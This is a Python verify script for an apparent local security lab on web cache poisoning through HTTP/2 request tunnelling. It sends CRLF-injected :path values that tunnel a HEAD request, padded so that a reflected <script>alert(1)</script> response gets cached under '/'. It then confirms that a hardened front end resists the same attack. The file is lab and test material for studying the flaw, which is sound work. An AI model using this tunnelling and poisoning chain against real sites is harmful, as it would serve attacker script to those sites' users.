#!/usr/bin/env python3
"""
Verify script for: Web cache poisoning via HTTP/2 request tunnelling (EXPERT)

Attack chain:
  1. Normal GET / returns 200 and is cached.
  2. CRLF injection in :path is accepted by vulnerable FE (tunnel a probe request).
  3. Tunnel a GET /resources?x=<script>alert(1)</script> (padded) via :path injection
     on HEAD / -> the 302 response with reflected XSS gets cached under "/".
  4. A fresh GET / within the cache window returns the poisoned content containing
     the raw <script>alert(1)</script> payload.
  5. Secure FE strips CRLF -> no tunnelling, cache stays clean.
"""
import os
import socket
import sys
import time
import h2.connection
import h2.config
import h2.events
import h2.stream

# h2 library raises InvalidBodyLengthError for HEAD responses with DATA frames
h2.stream.H2Stream._track_content_length = lambda self, received, end_stream: None
h2.stream.H2Stream._initialize_content_length = lambda self, *a, **kw: None

VULN_FE = int(os.environ.get('VULN_FE', '6300'))
SECURE_FE = int(os.environ.get('SECURE_FE', '6301'))

PASS = 0
FAIL = 0


def check(name, cond, detail=''):
    global PASS, FAIL
    if cond:
        PASS += 1
        print(f'[OK]   {name}' + (f' -- {detail}' if detail else ''))
    else:
        FAIL += 1
        print(f'[FAIL] {name}' + (f' -- {detail}' if detail else ''))


def h2_request(port, headers, method='GET', path='/', body=b''):
    """Send one HTTP/2 request (prior knowledge) and read the full response.
    Returns (status_str, headers_list, body_bytes)."""
    sock = socket.create_connection(('127.0.0.1', port), timeout=15)
    config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    # Read server SETTINGS (h2 auto-ACKs via data_to_send)
    data = sock.recv(65536)
    conn.receive_data(data)
    sock.sendall(conn.data_to_send())

    # Build headers manually via hpack to bypass h2's header validation
    import hpack
    enc = hpack.Encoder()
    h2_headers = [
        (b':method', method.encode()),
        (b':path', path.encode('latin-1') if isinstance(path, str) else path),
        (b':scheme', b'http'),
        (b':authority', f'localhost:{port}'.encode()),
    ]
    for h in headers:
        name = h[0].encode('latin-1') if isinstance(h[0], str) else h[0]
        value = h[1].encode('latin-1') if isinstance(h[1], str) else h[1]
        h2_headers.append((name, value))

    # Use h2 library's send_headers (stream 1 is the correct first client stream)
    conn.send_headers(1, h2_headers, end_stream=(len(body) == 0))
    sock.sendall(conn.data_to_send())

    if body:
        conn.send_data(1, body, end_stream=True)
        sock.sendall(conn.data_to_send())

    status = None
    resp_headers = []
    resp_body = b''
    got_stream_ended = False
    try:
        sock.settimeout(10)
        while not got_stream_ended:
            data = sock.recv(65536)
            if not data:
                break
            try:
                events = conn.receive_data(data)
            except h2.exceptions.ProtocolError:
                # Server may send frames on stream 0 or unexpected IDs after
                # sending the response; if we already got status+body, stop.
                if status is not None:
                    break
                raise
            for ev in events:
                if isinstance(ev, h2.events.ResponseReceived):
                    for h in ev.headers:
                        ns = h[0].decode('latin-1') if isinstance(h[0], bytes) else h[0]
                        vs = h[1].decode('latin-1') if isinstance(h[1], bytes) else h[1]
                        if ns == ':status':
                            status = vs
                        else:
                            resp_headers.append((ns, vs))
                elif isinstance(ev, h2.events.DataReceived):
                    resp_body += ev.data
                    try:
                        conn.acknowledge_received_data(ev.flow_controlled_length, ev.stream_id)
                    except Exception:
                        pass
                elif isinstance(ev, h2.events.StreamEnded):
                    got_stream_ended = True
                elif isinstance(ev, h2.events.StreamReset):
                    got_stream_ended = True
            try:
                out = conn.data_to_send()
                if out:
                    sock.sendall(out)
            except Exception:
                pass
    except Exception:
        pass
    try:
        sock.close()
    except Exception:
        pass
    return status, resp_headers, resp_body


def get_header(headers, name):
    for k, v in headers:
        if k.lower() == name.lower():
            return v
    return None


def main():
    global PASS, FAIL
    PASS = 0
    FAIL = 0
    # ============================================================================
    print('=== Lab: Web cache poisoning via HTTP/2 request tunnelling (EXPERT) ===')
    print(f'Vulnerable FE: localhost:{VULN_FE}, Secure FE: localhost:{SECURE_FE}')
    print()

    # --- Test 1: Normal GET / is cached ---
    print('=== Test 1: Normal GET / returns 200 and gets cached ===')
    status, hdrs, body = h2_request(VULN_FE, [], method='GET', path='/')
    check('GET / returns 200', status == '200', f'status={status}')
    check('Home page content', b'Welcome to the blog' in body, '')
    cache_control = get_header(hdrs, 'cache-control')
    check('Cache-Control: max-age present', cache_control is not None and 'max-age' in cache_control, f'cache-control={cache_control}')

    # Second request should be a cache HIT
    status2, hdrs2, body2 = h2_request(VULN_FE, [], method='GET', path='/')
    x_cache = get_header(hdrs2, 'x-cache')
    check('Second GET / is cache HIT', x_cache == 'HIT', f'x-cache={x_cache}')

    # --- Test 2: CRLF injection in :path tunnels a probe request ---
    print()
    print('=== Test 2: :path CRLF injection tunnels a probe request ===')
    probe_path = '/?cb=probe HTTP/1.1\r\nFoo: bar'
    status, hdrs, body = h2_request(VULN_FE, [], method='GET', path=probe_path)
    check('CRLF-injected :path gets a response', status is not None, f'status={status}')

    # --- Test 3: Full tunnel via :path with HEAD method ---
    print()
    print('=== Test 3: Tunnel GET /post?postId=3 via :path on HEAD / ===')
    tunnel_path = (
        '/?cb=tunnel HTTP/1.1\r\n'
        'Host: localhost\r\n'
        '\r\n'
        'GET /post?postId=3 HTTP/1.1\r\n'
        'Foo: bar'
    )
    status, hdrs, body = h2_request(VULN_FE, [], method='HEAD', path=tunnel_path)
    check('HEAD with tunnelled :path returns 200', status == '200', f'status={status}')

    # --- Test 4: Cache poisoning ---
    print()
    print('=== Test 4: Poison cache for / with reflected XSS via /resources ===')
    # Evict any cached '/' so the poison request actually goes to backend
    # and its tunnelled response is what gets cached under '/'.
    status, hdrs, body = h2_request(VULN_FE, [], method='GET', path='/?cb=evict&x=1')
    # Measure home page CL via a non-cacheable path
    status, hdrs, body = h2_request(VULN_FE, [], method='GET', path='/?cb=measure')
    cl = get_header(hdrs, 'content-length')
    home_cl = int(cl) if cl else len(body)
    print(f'  Home page Content-Length: {home_cl}')

    xss_payload = '<script>alert(1)</script>'
    padding_len = home_cl + 200
    padding = 'A' * padding_len
    tunnelled_path = f'/resources?x={xss_payload}{padding}'

    poison_path = (
        '/ HTTP/1.1\r\n'
        'Host: localhost\r\n'
        '\r\n'
        f'GET {tunnelled_path} HTTP/1.1\r\n'
        'Foo: bar'
    )
    status, hdrs, body = h2_request(VULN_FE, [], method='HEAD', path=poison_path)
    check('Poison request (HEAD with tunnel) returns a response', status is not None, f'status={status}')

    # --- Test 5: Fetch / again — should be poisoned ---
    print()
    print('=== Test 5: GET / returns poisoned content with XSS payload ===')
    status, hdrs, body = h2_request(VULN_FE, [], method='GET', path='/')
    body_str = body.decode('utf-8', errors='replace')
    x_cache = get_header(hdrs, 'x-cache')
    check('GET / after poison returns 200', status == '200', f'status={status}, x-cache={x_cache}')
    check('Poisoned cache contains <script>alert(1)</script>', '<script>alert(1)</script>' in body_str,
          body_str[:300] if body_str else 'empty')

    # --- Test 6: Secure FE blocks CRLF in :path ---
    print()
    print('=== Test 6: Secure frontend blocks :path CRLF injection ===')
    status, hdrs, body = h2_request(SECURE_FE, [], method='GET', path='/')
    check('Secure FE normal GET / works', status == '200', f'status={status}')

    poison_path_secure = (
        '/ HTTP/1.1\r\n'
        'Host: localhost\r\n'
        '\r\n'
        f'GET {tunnelled_path} HTTP/1.1\r\n'
        'Foo: bar'
    )
    status, hdrs, body = h2_request(SECURE_FE, [], method='HEAD', path=poison_path_secure)
    check('Secure FE HEAD with CRLF :path still returns response (sanitized)', status is not None, f'status={status}')

    status, hdrs, body = h2_request(SECURE_FE, [], method='GET', path='/')
    body_str = body.decode('utf-8', errors='replace')
    check('Secure FE cache NOT poisoned (no XSS payload)', '<script>alert(1)</script>' not in body_str,
          body_str[:200] if body_str else 'empty')
    check('Secure FE home page is clean', 'Welcome to the blog' in body_str, '')

    # ============================================================================
    print()
    print('=' * 40)
    if FAIL == 0:
        print(f'RESULT: SOLVED ({PASS} passed, {FAIL} failed)')
    else:
        print(f'RESULT: FAILED ({PASS} passed, {FAIL} failed)')
    print('=' * 40)
    sys.exit(1 if FAIL > 0 else 0)


if __name__ == '__main__':
    main()
